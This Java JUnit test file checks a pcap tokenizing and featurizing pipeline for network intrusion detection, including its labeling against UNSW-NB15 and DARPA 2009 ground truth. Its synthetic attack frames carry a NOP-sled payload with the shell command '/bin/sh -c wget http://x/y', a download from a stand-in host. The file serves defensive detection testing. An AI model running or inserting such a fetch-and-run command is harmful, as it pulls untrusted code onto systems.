package ca.cp422.parallelpcap;

import static org.junit.jupiter.api.Assertions.assertArrayEquals;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

import java.io.ByteArrayInputStream;
import java.io.IOException;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.List;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

class PipelineTest {
    @TempDir
    Path tmp;

    @AfterEach
    void resetThreads() {
        Parallel.setThreads(1);
    }

    private static List<Fixtures.Frame> traffic(long t0) {
        List<Fixtures.Frame> out = new ArrayList<>();
        byte[] http = "GET /index.html HTTP/1.1\r\nHost: example\r\n\r\n".getBytes(StandardCharsets.US_ASCII);
        byte[] evil = "\u0090\u0090\u0090\u0090/bin/sh -c 'wget http://x/y'".getBytes(StandardCharsets.ISO_8859_1);
        for (int i = 0; i < 200; i++) {
            out.add(new Fixtures.Frame(t0 + i, i, Fixtures.frame(6, "59.166.0.1", 40000 + i % 5, "149.171.126.1",
                    80, http, 0)));
            if (i % 10 == 0) {
                out.add(new Fixtures.Frame(t0 + i, 500, Fixtures.frame(6, "175.45.176.1", 5555, "149.171.126.2",
                        445, evil, 0)));
            }
            if (i % 50 == 0) {
                out.add(new Fixtures.Frame(t0 + i, 900, Fixtures.arp()));
            }
        }
        return out;
    }

    private void writeData(long t0) throws IOException {
        Path in = Files.createDirectories(tmp.resolve("pcaps"));
        Files.write(in.resolve("1.pcap"), Fixtures.pcap(traffic(t0)));
        Files.write(in.resolve("2.pcap"), Fixtures.pcap(traffic(t0 + 1000), false, true));
        Files.writeString(in.resolve("notes.txt"), "not a pcap");
        // UNSW-NB15 raw flow row (49 columns): the attacker flow during the first file only
        String[] row = new String[49];
        java.util.Arrays.fill(row, "0");
        row[0] = "175.45.176.1";
        row[1] = "5555";
        row[2] = "149.171.126.2";
        row[3] = "445";
        row[4] = "tcp";
        row[28] = Long.toString(t0);
        row[29] = Long.toString(t0 + 200);
        row[47] = "Exploits";
        row[48] = "1";
        String benign = "59.166.0.1,40000,149.171.126.1,80,tcp" + ",0".repeat(23) + "," + t0 + "," + (t0 + 200)
                + ",0".repeat(17) + ",,0";
        Files.writeString(tmp.resolve("UNSW-NB15_1.csv"), String.join(",", row) + "\n" + benign + "\n");
    }

    private static float[] randomEmbeddings(int rows, int dim) {
        java.util.Random rnd = new java.util.Random(7);
        float[] e = new float[rows * dim];
        for (int i = 0; i < e.length; i++) {
            e[i] = rnd.nextFloat() - 0.5f;
        }
        return e;
    }

    @Test
    void tokensFeaturesAndTestPhaseAgree() throws IOException {
        long t0 = 1421927414L;
        writeData(t0);
        Parallel.setThreads(4);
        Path out = tmp.resolve("work");
        ReadPcap rp = new ReadPcap(tmp.resolve("pcaps").toString(), new int[] {2}, 100, out.toString(), false);
        rp.run();

        CountDictionary d = CountDictionary.load(out.resolve("dict/dictionary.bin"));
        assertEquals(100, d.getVocabSize());
        assertTrue(d.numIds() <= 100);
        assertEquals(rp.getDictionary().numKeys(), d.numKeys());
        for (int id = 1; id < d.numIds(); id++) {
            assertEquals(rp.getDictionary().keyString(id), d.keyString(id));
        }

        // intVector: flat little-endian int64
        byte[] flat = Files.readAllBytes(out.resolve("intVector/intVector_1.bin"));
        assertEquals(0, flat.length % 8);
        ByteBuffer bb = ByteBuffer.wrap(flat).order(ByteOrder.LITTLE_ENDIAN);
        long maxId = 0;
        while (bb.hasRemaining()) {
            maxId = Math.max(maxId, bb.getLong());
        }
        assertTrue(maxId < 100);

        int dim = 8;
        float[] emb = randomEmbeddings(100, dim);
        String labels = tmp.resolve("UNSW-NB15_1.csv").toString();
        Packet2Vec p2v = new Packet2Vec(emb, 100, dim, labels, "unsw", false);
        float[] x = p2v.generateX(out.resolve("intVectorVector/intVectorVector_1.bin").toString());
        int[] y = p2v.generateY(out.resolve("pcaps/1.bin").toString());
        int n = traffic(t0).size();
        assertEquals(n * dim, x.length);
        assertEquals(n, y.length);
        assertEquals(20, java.util.Arrays.stream(y).sum());
        String[] cats = p2v.attacks(out.resolve("pcaps/1.bin").toString());
        assertEquals(20, java.util.Arrays.stream(cats).filter("Exploits"::equals).count());

        // second file is 1000 s later: outside the attack window
        int[] y2 = p2v.generateY(out.resolve("pcaps/2.bin").toString());
        assertEquals(0, java.util.Arrays.stream(y2).sum());

        // ARP frames (shorter than 38 + 2 bytes? no: 42 bytes) and every vector is finite
        for (float v : x) {
            assertTrue(Float.isFinite(v));
        }

        // lengths file: one int32 per packet, summing to the intVector token count
        ByteBuffer lb = ByteBuffer.wrap(Files.readAllBytes(out.resolve("lengths/lengths_1.bin")))
                .order(ByteOrder.LITTLE_ENDIAN);
        assertEquals(n, lb.remaining() / 4);
        long total = 0;
        while (lb.hasRemaining()) {
            total += lb.getInt();
        }
        assertEquals(flat.length / 8, total);

        // attack codes: 0 = Normal, the rest index into the names list
        java.util.List<String> names = new java.util.ArrayList<>();
        int[] codes = p2v.attackCodes(out.resolve("pcaps/1.bin").toString(), names);
        assertEquals(java.util.List.of("Normal", "Exploits"), names);
        for (int i = 0; i < n; i++) {
            assertEquals(y[i], codes[i] == 0 ? 0 : 1);
        }

        // test-set translation with the training dictionary matches the training-side files for the same pcaps
        Path test = tmp.resolve("test");
        ReadPcap.translateDirectory(out.resolve("dict/dictionary.bin").toString(), tmp.resolve("pcaps").toString(),
                test.toString(), false);
        for (String f : new String[] {"intVector/intVector_1.bin", "lengths/lengths_2.bin", "pcaps/1.bin",
                "intVectorVector/intVectorVector_2.bin"}) {
            assertArrayEquals(Files.readAllBytes(out.resolve(f)), Files.readAllBytes(test.resolve(f)), f);
        }

        // The test phase on the raw pcap gives the same features and labels as the training-side path
        TestPcap tp = new TestPcap(out.resolve("dict/dictionary.bin").toString(), emb, 100, dim, new int[] {2},
                labels, "unsw", false);
        float[] xt = tp.featureVector(tmp.resolve("pcaps/1.pcap").toString());
        assertArrayEquals(x, xt, 1e-6f);
        assertArrayEquals(y, tp.labelVector());
    }

    @Test
    void tokenizerChunksMatchTokenFiles() throws IOException {
        long t0 = 1421927414L;
        writeData(t0);
        Parallel.setThreads(3);
        Path out = tmp.resolve("work");
        new ReadPcap(tmp.resolve("pcaps").toString(), new int[] {2}, 100, out.toString(), false).run();
        Path dict2 = tmp.resolve("dict2/dictionary.bin");
        ReadPcap.buildDictionary(tmp.resolve("pcaps").toString(), new int[] {2}, 100, dict2.toString(), false);
        assertArrayEquals(Files.readAllBytes(out.resolve("dict/dictionary.bin")), Files.readAllBytes(dict2));
        assertTrue(Files.notExists(tmp.resolve("dict2/pcaps")));

        String labels = tmp.resolve("UNSW-NB15_1.csv").toString();
        Packet2Vec p2v = new Packet2Vec(labels, "unsw", false);
        int[] y = p2v.generateY(out.resolve("pcaps/1.bin").toString());
        java.util.List<PacketInfo> info = TokenFiles.readInfo(out.resolve("pcaps/1.bin"));
        int[][] expected;
        try (TokenFiles.TokenReader r = new TokenFiles.TokenReader(out.resolve("intVectorVector/intVectorVector_1.bin"))) {
            expected = r.nextChunk(Integer.MAX_VALUE);
        }
        try (PacketTokenizer tok = new PacketTokenizer(dict2.toString(), "unsw", labels)) {
            tok.open(tmp.resolve("pcaps/1.pcap").toString());
            int seen = 0;
            while (true) {
                PacketTokenizer.TokenChunk c = tok.nextChunk(37);
                if (c.getSize() == 0) {
                    break;
                }
                assertEquals(seen, c.getFirstIndex());
                int off = 0;
                for (int i = 0; i < c.getSize(); i++) {
                    int k = seen + i;
                    int[] ids = java.util.Arrays.copyOfRange(c.getIds(), off, off + c.getLengths()[i]);
                    off += c.getLengths()[i];
                    assertArrayEquals(expected[k], ids, "packet " + k);
                    assertEquals(y[k], c.getLabels()[i]);
                    assertEquals(y[k] == 1, c.getAttackCodes()[i] > 0);
                    assertEquals(info.get(k).srcIp, c.getSrcIp()[i]);
                    assertEquals(info.get(k).tsSec, c.getTsSec()[i]);
                }
                assertEquals(c.getIds().length, off);
                seen += c.getSize();
            }
            assertEquals(expected.length, seen);
            assertEquals(java.util.List.of("Normal", "Exploits"), java.util.List.of(tok.categoryNames()));
        }
    }

    @Test
    void threadCountDoesNotChangeResults() throws IOException {
        writeData(1000);
        Path a = tmp.resolve("a");
        Path b = tmp.resolve("b");
        Parallel.setThreads(1);
        new ReadPcap(tmp.resolve("pcaps").toString(), new int[] {2, 3}, 64, a.toString(), false).run();
        Parallel.setThreads(8);
        new ReadPcap(tmp.resolve("pcaps").toString(), new int[] {2, 3}, 64, b.toString(), false).run();
        for (String f : new String[] {"intVector/intVector_1.bin", "intVectorVector/intVectorVector_2.bin",
                "pcaps/1.bin"}) {
            assertArrayEquals(Files.readAllBytes(a.resolve(f)), Files.readAllBytes(b.resolve(f)), f);
        }
    }

    @Test
    void featurizerRejectsMismatchedModel() throws IOException {
        writeData(1000);
        Path out = tmp.resolve("work");
        new ReadPcap(tmp.resolve("pcaps").toString(), new int[] {2}, 100, out.toString(), false).run();
        String dict = out.resolve("dict/dictionary.bin").toString();
        assertThrows(IllegalArgumentException.class,
                () -> new TestPcap(dict, randomEmbeddings(100, 4), 100, 4, new int[] {3}, null, "none", false));
        assertThrows(IllegalArgumentException.class,
                () -> new TestPcap(dict, randomEmbeddings(10, 4), 10, 4, new int[] {2}, null, "none", false));
    }

    @Test
    void streamFeaturizerMatchesBatchPath() throws Exception {
        writeData(1000);
        Path out = tmp.resolve("work");
        new ReadPcap(tmp.resolve("pcaps").toString(), new int[] {2}, 100, out.toString(), false).run();
        String dict = out.resolve("dict/dictionary.bin").toString();
        float[] emb = randomEmbeddings(100, 8);
        TestPcap tp = new TestPcap(dict, emb, 100, 8, new int[] {2}, null, "none", false);
        float[] expected = tp.featureVector(tmp.resolve("pcaps/1.pcap").toString());

        try (StreamFeaturizer sf = new StreamFeaturizer(dict, emb, 100, 8, new int[] {2})) {
            sf.openStream(new ByteArrayInputStream(Files.readAllBytes(tmp.resolve("pcaps/1.pcap"))), "mem");
            List<Float> got = new ArrayList<>();
            int packets = 0;
            while (true) {
                StreamFeaturizer.StreamBatch b = sf.nextBatch(37, 1000);
                for (float v : b.getFeatures()) {
                    got.add(v);
                }
                packets += b.getSize();
                assertTrue(b.getSize() <= 37);
                if (b.isEof()) {
                    break;
                }
            }
            assertEquals(traffic(1000).size(), packets);
            float[] g = new float[got.size()];
            for (int i = 0; i < g.length; i++) {
                g[i] = got.get(i);
            }
            assertArrayEquals(expected, g, 1e-6f);
            assertTrue(sf.nextBatch(10, 10).isEof());
        }
    }

    @Test
    void darpaLabelerPort() throws IOException {
        Path csv = tmp.resolve("darpa.csv");
        Files.writeString(csv, "Event Type,C2S ID,Source IP,Source Port(s),Destination IP,Destination Port(s),"
                + "Start Time,Stop Time\n"
                + "scan /usr/bin/nmap,43562,151.243.222.89,54527,172.28.52.6,22321,11/3/2009 8:20,11/3/2009 8:21\n");
        Darpa2009Labeler l = new Darpa2009Labeler(csv.toString());
        long start = java.time.LocalDateTime.of(2009, 11, 3, 13, 20).toEpochSecond(java.time.ZoneOffset.UTC);
        PacketInfo hit = new PacketInfo(start + 30, 0, Fixtures.ip("151.243.222.89"), Fixtures.ip("172.28.52.6"),
                1, 2, 6, 60);
        PacketInfo miss = new PacketInfo(start - 1, 0, Fixtures.ip("151.243.222.89"), Fixtures.ip("172.28.52.6"),
                1, 2, 6, 60);
        assertEquals(1, l.label(hit));
        assertEquals("scan /usr/bin/nmap", l.category(hit));
        assertEquals(0, l.label(miss));
    }

    @Test
    void unswGroundTruthFormatAndReverseDirection() throws IOException {
        Path gt = Files.createDirectories(tmp.resolve("gt")).resolve("UNSW-NB15_GT.csv");
        Files.writeString(gt, "Start time,Last time,Attack category,Attack subcategory,Protocol,Source IP,"
                + "Source Port,Destination IP,Destination Port,Attack Name,Attack Reference,.\n"
                + "100,110,Reconnaissance,HTTP,tcp,175.45.176.1,0x15b3,149.171.126.2,80,\"Name, with comma\",-,\n");
        UnswNb15Labeler l = new UnswNb15Labeler(tmp.resolve("gt").toString());
        assertEquals(1, l.attackRows());
        PacketInfo reply = new PacketInfo(105, 0, Fixtures.ip("149.171.126.2"), Fixtures.ip("175.45.176.1"), 80,
                0x15b3, 6, 60);
        assertEquals(1, l.label(reply));
        assertEquals("Reconnaissance", l.category(reply));
        PacketInfo udp = new PacketInfo(105, 0, Fixtures.ip("149.171.126.2"), Fixtures.ip("175.45.176.1"), 80,
                0x15b3, 17, 60);
        assertEquals(0, l.label(udp));
    }
}
